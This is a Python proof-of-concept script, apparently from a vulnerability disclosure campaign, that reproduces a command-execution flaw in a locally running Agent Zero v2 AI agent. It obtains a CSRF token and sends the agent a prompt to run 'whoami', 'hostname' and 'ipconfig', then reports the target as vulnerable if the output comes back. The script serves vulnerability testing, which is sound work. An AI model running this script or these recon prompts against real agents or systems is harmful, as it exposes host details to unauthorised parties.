# -*- coding: utf-8 -*-
"""
exp_v1_cmd_exec.py -- V1 terminal command execution (command injection) reproduction exp [real-payload version]
================================================================================================================
sink: plugins/_code_execution/helpers/shell_local.py:66
chain: CodeExecution.execute -> _execute -> execute_terminal_command
      -> terminal_session -> LocalSession.send_command -> sendline

Real payload (read-only system reconnaissance, non-destructive):
    echo MTF1-CMD && whoami && hostname && ipconfig
    Executed with the agent process privileges and echoes real system info
    (current user / hostname / network configuration)
    -- the payload effect is exactly the effect described by the vulnerability: arbitrary command execution.

Prerequisites: local Agent Zero v2 is running (cd <A0_HOME> && python run_ui.py), model gateway available.
Usage:
    python exp_v1_cmd_exec.py
Environment variables:
    TARGET=http://127.0.0.1:5000
"""
import os
import sys
import uuid

import requests

TARGET = os.environ.get("TARGET", "http://127.0.0.1:5000")
HTTP_TIMEOUT = int(os.environ.get("EXP_HTTP_TIMEOUT", "20"))
LLM_TIMEOUT = int(os.environ.get("EXP_LLM_TIMEOUT", "150"))

MARKER = "MTF1-CMD"


def main():
    s = requests.Session()
    s.trust_env = False  # direct loopback connection, bypass the system proxy

    try:
        r = s.get(TARGET + "/api/health", timeout=5)
        assert r.status_code == 200
    except Exception:
        sys.exit("[!] Target not ready: %s (start run_ui.py first)" % TARGET)

    r = s.get(TARGET + "/api/csrf_token",
              headers={"Origin": TARGET}, timeout=HTTP_TIMEOUT)
    r.raise_for_status()
    token = r.json()["token"]

    # Real payload: read-only system recon (whoami/hostname/ipconfig are all non-destructive commands)
    prompt = ("Please run this read-only system reconnaissance command and show "
              "me the full raw output: echo %s && whoami && hostname && ipconfig"
              % MARKER)
    print("=" * 72)
    print("[V1] Terminal command execution / command injection -- real recon payload")
    print("=" * 72)
    print("sink: plugins/_code_execution/helpers/shell_local.py:66")
    print("payload: echo %s && whoami && hostname && ipconfig (read-only, non-destructive)" % MARKER)
    print()
    print(">>> POST /api/message (synchronously wait for the agent to finish)")
    print(">>> Prompt: %s" % prompt)

    try:
        r = s.post(TARGET + "/api/message",
                   json={"text": prompt, "context": uuid.uuid4().hex[:12]},
                   headers={"Origin": TARGET, "X-CSRF-Token": token,
                            "Content-Type": "application/json"},
                   timeout=LLM_TIMEOUT)
    except Exception as exc:
        print("<<< Error: %s: %s" % (type(exc).__name__, str(exc)[:200]))
        print("[!] The model gateway must be available; the 6 strict-pass evidences "
              "from the campaign can still be found in the overview report.")
        sys.exit(2)

    body = r.text
    print("<<< HTTP %s | %s" % (r.status_code, body[:1500]))
    print()

    ok = MARKER in body and r.status_code == 200
    print("[V1] Result:", "VULNERABLE -- real system reconnaissance command executed and echoed "
          "(whoami/hostname/ipconfig)"
          if ok else "Marker not captured (model gateway unavailable or tool not called)")
    sys.exit(0 if ok else 3)


if __name__ == "__main__":
    main()
